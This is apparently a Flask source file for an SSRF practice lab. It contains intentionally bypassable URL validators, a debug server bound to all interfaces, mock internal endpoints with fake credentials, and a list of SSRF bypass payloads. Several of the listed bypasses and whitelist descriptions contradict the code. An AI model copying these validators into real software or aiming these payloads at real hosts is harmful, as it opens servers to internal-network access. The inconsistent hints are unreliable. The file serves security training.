# app.py - SSRF Lab with Bypassable Defenses
from flask import Flask, render_template_string, request, jsonify
import requests
import urllib.parse
import socket
import re
import ipaddress
from urllib.parse import urlparse

app = Flask(__name__)

HTML_TEMPLATE = '''
<!DOCTYPE html>
<html>
<head>
    <title>SSRF Lab - Defense Bypass Practice</title>
    <style>
        body { font-family: Arial, sans-serif; max-width: 1000px; margin: 0 auto; padding: 20px; background: #f5f5f5; }
        .container { background: white; border-radius: 8px; padding: 20px; margin-bottom: 20px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
        input[type="text"] { width: 80%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; border-radius: 4px; font-size: 14px; }
        button { padding: 12px 24px; background: #007bff; color: white; border: none; border-radius: 4px; cursor: pointer; font-size: 14px; }
        button:hover { background: #0056b3; }
        .result { margin-top: 20px; padding: 15px; background: #f8f9fa; border-radius: 4px; border-left: 4px solid #28a745; }
        .error { color: #dc3545; border-left-color: #dc3545; }
        .info { background: #e7f3ff; padding: 15px; margin-bottom: 20px; border-left: 4px solid #007bff; border-radius: 4px; }
        pre { white-space: pre-wrap; word-wrap: break-word; background: #fff; padding: 10px; border-radius: 4px; overflow-x: auto; font-size: 12px; }
        .defense-badge { display: inline-block; padding: 4px 8px; background: #ffc107; color: #333; border-radius: 4px; font-size: 12px; margin: 5px; }
        .bypassed { background: #dc3545; color: white; }
        select { padding: 8px; margin: 10px 0; border-radius: 4px; border: 1px solid #ddd; }
    </style>
</head>
<body>
    <h1>🔍 SSRF Lab - Defense Bypass Practice</h1>
    <div class="info">
        <strong>🎯 Goal:</strong> Bypass each defense mechanism to access internal endpoints!<br>
        <strong>Internal endpoint to reach:</strong> <code>http://127.0.0.1:5000/internal/secret</code>
    </div>
    
    <div class="container">
        <h3>⚙️ Defense Configuration</h3>
        <form method="GET" action="/set-defense">
            <label>Select defense to bypass:</label>
            <select name="defense" onchange="this.form.submit()">
                <option value="none" {{ 'selected' if defense == 'none' else '' }}>No Defense (Baseline)</option>
                <option value="blacklist" {{ 'selected' if defense == 'blacklist' else '' }}>Blacklist (localhost, 127.0.0.1, 192.168.*)</option>
                <option value="whitelist" {{ 'selected' if defense == 'whitelist' else '' }}>Whitelist (only example.com, google.com)</option>
                <option value="regex" {{ 'selected' if defense == 'regex' else '' }}>Regex Validation (localhost pattern)</option>
                <option value="dns_rebind" {{ 'selected' if defense == 'dns_rebind' else '' }}>DNS Resolution Check</option>
                <option value="redirect" {{ 'selected' if defense == 'redirect' else '' }}>Redirect Validation</option>
            </select>
        </form>
        <div class="info">
            <strong>Current Defense:</strong> 
            {% if defense == 'none' %}
                <span style="color: #28a745;">No Defense - Easy Mode</span>
            {% elif defense == 'blacklist' %}
                <span style="color: #ffc107;">Blacklist Mode - Bypass with encoding, redirects, etc.</span>
            {% elif defense == 'whitelist' %}
                <span style="color: #ffc107;">Whitelist Mode - Bypass with open redirects, DNS tricks</span>
            {% elif defense == 'regex' %}
                <span style="color: #ffc107;">Regex Mode - Bypass with newlines, tabs, URL tricks</span>
            {% elif defense == 'dns_rebind' %}
                <span style="color: #ffc107;">DNS Rebind Mode - Bypass with DNS rebinding attacks</span>
            {% elif defense == 'redirect' %}
                <span style="color: #ffc107;">Redirect Mode - Bypass with redirect chains</span>
            {% endif %}
        </div>
    </div>
    
    <div class="container">
        <h3>🔗 Fetch URL</h3>
        <form method="POST" action="/fetch">
            <input type="text" name="url" placeholder="Enter URL to fetch" required style="width: 70%;">
            <button type="submit">Fetch Content</button>
        </form>
        
        {% if result %}
        <div class="result">
            <h4>📄 Response from {{ url }}:</h4>
            <pre>{{ result }}</pre>
        </div>
        {% endif %}
        
        {% if error %}
        <div class="result error">
            <h4>❌ Error:</h4>
            <pre>{{ error }}</pre>
        </div>
        {% endif %}
    </div>
    
    <div class="container">
        <h3>💡 Bypass Techniques</h3>
        <details>
            <summary>Click to see bypass examples</summary>
            <div style="padding: 10px;">
                <h4>Blacklist Bypass:</h4>
                <code>http://127.0.0.1.nip.io:5000/internal/secret</code><br>
                <code>http://0.0.0.0:5000/internal/secret</code><br>
                <code>http://localhost@evil.com:5000/internal/secret</code><br>
                <code>http://2130706433:5000/internal/secret</code> (Decimal IP)<br>
                <code>http://0x7f000001:5000/internal/secret</code> (Hex IP)<br>
                
                <h4>Whitelist Bypass:</h4>
                <code>http://example.com@127.0.0.1:5000/internal/secret</code><br>
                <code>http://127.0.0.1:5000/internal/secret#@example.com</code><br>
                
                <h4>Regex Bypass:</h4>
                <code>http://127.0.0.1:5000/internal/secret%00</code><br>
                <code>http://127.0.0.1:5000/internal/secret?anything</code><br>
                <code>http://0x7f000001:5000/internal/secret</code> (Hex IP)
                
                <h4>Redirect Bypass:</h4>
                <code>http://your-server.com/redirect?url=http://127.0.0.1:5000/internal/secret</code>

                <h4>DNS Rebind Bypass:</h4>
                <code>https://httpbin.org/redirect-to?url=http://7f000001.08080808.rbndr.us:5000/internal/secret</code>
            </div>
        </details>
    </div>
</body>
</html>
'''

# Defense configurations
current_defense = 'none'

def is_ip_blacklisted(hostname):
    """Blacklist defense - blocks localhost, 127.0.0.1, private IPs"""
    blocked = ['localhost', '127.0.0.1', '0.0.0.0', '::1']
    
    # Block private IP ranges
    try:
        ip = ipaddress.ip_address(hostname)
        if ip.is_private or ip.is_loopback:
            return True
    except:
        pass
    
    return hostname in blocked

def is_url_whitelisted(url):
    # VULNERABLE: This only checks if the domain exists ANYWHERE in the string
    # It is not anchored to the hostname.
    allowed_domains = ['google.com', 'github.com']
    return any(domain in url for domain in allowed_domains)

def validate_with_regex(url):
    """Regex defense - tries to block localhost patterns"""
    # Weak regex that can be bypassed
    pattern = r'localhost|127\.0\.0\.1|192\.168\.|10\.|172\.'
    return re.search(pattern, url, re.IGNORECASE) is not None

def validate_dns_resolution(url):
    """DNS rebinding defense - checks if IP is public"""
    parsed = urlparse(url)
    try:
        # Resolve DNS
        ip = socket.gethostbyname(parsed.hostname)
        # Check if IP is private
        ip_obj = ipaddress.ip_address(ip)
        if ip_obj.is_private or ip_obj.is_loopback:
            return False, f"Blocked: {parsed.hostname} resolves to private IP {ip}"
        return True, None
    except:
        return False, "DNS resolution failed"

def validate_redirect(url):
    """Redirect defense - checks final URL after redirects"""
    try:
        # Follow redirects and check final URL
        response = requests.get(url, timeout=5, allow_redirects=True, verify=False)
        final_url = response.url
        
        # Check if final URL is internal
        parsed = urlparse(final_url)
        ip = socket.gethostbyname(parsed.hostname)
        ip_obj = ipaddress.ip_address(ip)
        
        if ip_obj.is_private or ip_obj.is_loopback:
            return False, f"Redirect blocked: {final_url} points to internal IP"
        return True, None
    except Exception as e:
        return False, f"Redirect validation failed: {e}"

@app.route('/fetch', methods=['POST'])
def fetch_url():
    global current_defense
    url = request.form.get('url', '')
    
    if not url:
        return render_template_string(HTML_TEMPLATE, error="No URL provided", result=None, url=None, defense=current_defense)
    
    try:
        # Apply selected defense
        if current_defense == 'blacklist':
            parsed = urlparse(url)
            if is_ip_blacklisted(parsed.hostname):
                return render_template_string(HTML_TEMPLATE, 
                    error=f"🚫 Blacklist defense blocked: {parsed.hostname} is not allowed", 
                    result=None, url=url, defense=current_defense)
        
        elif current_defense == 'whitelist':
            if not is_url_whitelisted(url):
                return render_template_string(HTML_TEMPLATE,
                    error=f"🚫 Whitelist defense blocked: Only whitelisted domains allowed",
                    result=None, url=url, defense=current_defense)
        
        elif current_defense == 'regex':
            if validate_with_regex(url):
                return render_template_string(HTML_TEMPLATE,
                    error=f"🚫 Regex defense blocked: URL contains blocked pattern",
                    result=None, url=url, defense=current_defense)
        
        elif current_defense == 'dns_rebind':
            valid, error = validate_dns_resolution(url)
            if not valid:
                return render_template_string(HTML_TEMPLATE,
                    error=f"🚫 DNS validation defense blocked: {error}",
                    result=None, url=url, defense=current_defense)
        
        elif current_defense == 'redirect':
            valid, error = validate_redirect(url)
            if not valid:
                return render_template_string(HTML_TEMPLATE,
                    error=f"🚫 Redirect validation defense blocked: {error}",
                    result=None, url=url, defense=current_defense)
        
        # Make the request
        import urllib3
        urllib3.disable_warnings()
        
        response = requests.get(
            url,
            timeout=10,
            verify=False,
            allow_redirects=True,
            headers={'User-Agent': 'SSRF-Lab/1.0'}
        )
        
        content = f"=== Status: {response.status_code} ===\n"
        content += f"=== Headers ===\n{response.headers}\n\n"
        content += f"=== Body ===\n{response.text}"
        
        if len(content) > 5000:
            content = content[:5000] + "\n\n... (truncated)"
        
        return render_template_string(HTML_TEMPLATE, 
            result=content, 
            error=None, 
            url=url,
            defense=current_defense)
        
    except Exception as e:
        return render_template_string(HTML_TEMPLATE,
            error=f"Request failed: {str(e)}",
            result=None,
            url=url,
            defense=current_defense)

@app.route('/set-defense')
def set_defense():
    global current_defense
    defense = request.args.get('defense', 'none')
    current_defense = defense
    return render_template_string(HTML_TEMPLATE, result=None, error=None, url=None, defense=current_defense)

@app.route('/')
def index():
    global current_defense
    return render_template_string(HTML_TEMPLATE, result=None, error=None, url=None, defense=current_defense)

# Secret internal endpoint to reach
@app.route('/internal/secret')
def internal_secret():
    return jsonify({
        "flag": "SSRF{you_bypassed_the_defense!}",
        "message": "Congratulations! You reached the internal endpoint!",
        "secret_data": "This is sensitive internal information",
        "timestamp": "2024-01-01T00:00:00Z"
    })

# More internal endpoints for practice
@app.route('/internal/api/admin')
def internal_admin():
    return jsonify({
        "secret": "SSRF_Flag{bypassed_blacklist}",
        "message": "Admin panel accessed",
        "api_key": "sk-ssrf-lab-2024",
        "internal_ip": "127.0.0.1"
    })

@app.route('/internal/database')
def internal_db():
    return jsonify({
        "database": "users_db",
        "tables": ["users", "passwords", "secrets"],
        "credentials": "admin:SuperSecret123"
    })

@app.route('/internal/metadata')
def internal_metadata():
    return jsonify({
        "instance_id": "i-1234567890",
        "region": "us-east-1",
        "role": "admin-role",
        "credentials": {
            "access_key": "AKIAIOSFODNN7EXAMPLE",
            "secret_key": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
        }
    })

if __name__ == '__main__':
    import socket
    hostname = socket.gethostname()
    local_ip = socket.gethostbyname(hostname)
    
    print("=" * 60)
    print("🔥 SSRF Lab with Bypassable Defenses")
    print("=" * 60)
    print(f"📍 Local access: http://localhost:5000")
    print(f"📍 Network access: http://{local_ip}:5000")
    print("\n🎯 Challenge: Bypass each defense to access:")
    print("   http://127.0.0.1:5000/internal/secret")
    print("\n🛡️ Defenses to bypass:")
    print("   1. Blacklist - Blocked: localhost, 127.0.0.1, private IPs")
    print("   2. Whitelist - Only allows: example.com, google.com")
    print("   3. Regex - Weak pattern matching")
    print("   4. DNS Rebind - Checks if DNS resolves to public IP")
    print("   5. Redirect - Validates final URL after redirects")
    print("=" * 60)
    
    app.run(host='0.0.0.0', port=5000, debug=True)